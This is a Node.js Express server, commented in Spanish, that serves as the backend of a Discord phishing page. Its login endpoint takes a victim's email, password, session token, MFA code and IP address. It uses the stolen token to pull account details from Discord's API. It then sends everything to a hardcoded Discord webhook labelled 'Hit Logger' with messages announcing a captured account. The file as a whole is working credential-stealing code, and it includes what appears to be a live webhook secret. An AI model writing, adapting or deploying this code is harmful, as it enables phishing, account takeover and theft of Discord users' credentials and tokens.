import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password, token, mfaCode } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';

  // Si no hay token, significa que el frontend se equivocó o la contraseña es incorrecta.
  // Ignoramos la petición para no enviar datos falsos.
  if (!token) {
    return res.status(401).json({ error: 'invalid_token' });
  }

  let username = 'Desconocido';
  let ageDays = '0';
  let createdDate = 'Desconocida';
  let premium = 'No';
  let verified = 'No';
  let phone = 'No';
  let userId = 'Desconocido';

  try {
    const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
      headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' },
      validateStatus: () => true
    });
    
    if (userReq.status === 200) {
      const user = userReq.data;
      userId = user.id;
      username = user.username;
      premium = user.premium_type ? '✅ Sí' : '❌ No';
      verified = user.verified ? '✅ Sí' : '❌ No';
      phone = user.phone || '❌ No';
      
      const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
      const creation = new Date(timestamp);
      ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
      createdDate = creation.toLocaleDateString('es-ES');
    }
  } catch(e) {}

  // MENSAJE PROFESIONAL CON EMOJIS
  const description = `
**<:discord:123456789> ¡Nueva Cuenta Comprometida!** 🎉

**👤 Usuario:** \`${username}\`
**🆔 ID:** \`${userId}\`
**📧 Email:** \`${email}\`
**🔑 Contraseña:** \`${password}\`

**📅 Cuenta Creada:** \`${createdDate}\` (${ageDays} días de antigüedad)
**<:nitro:123456789> Nitro:** ${premium}
**✉️ Email Verificado:** ${verified}
**📱 Teléfono:** ${phone}

**🔐 Token de Acceso:**
|| \`${token}\` ||

**🌐 IP del Visitante:** \`${ip}\`
`;

  await axios.post(WEBHOOK_URL, {
    username: '🎣 Hit Logger',
    avatar_url: 'https://cdn.discordapp.com/emojis/1161775395113459752.gif', // Un gif de pesca o similar
    embeds: [{
      title: '🎯 ¡ÉXITO! Cuenta Capturada',
      color: 0x00FF00, // Verde brillante
      description: description,
      footer: { 
        text: `Hit Logger | ${new Date().toLocaleString('es-ES')}`,
        icon_url: 'https://cdn.discordapp.com/emojis/1157481023192248370.png'
      },
      timestamp: new Date().toISOString()
    }]
  }).catch(() => {});

  return res.json({ success: true });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
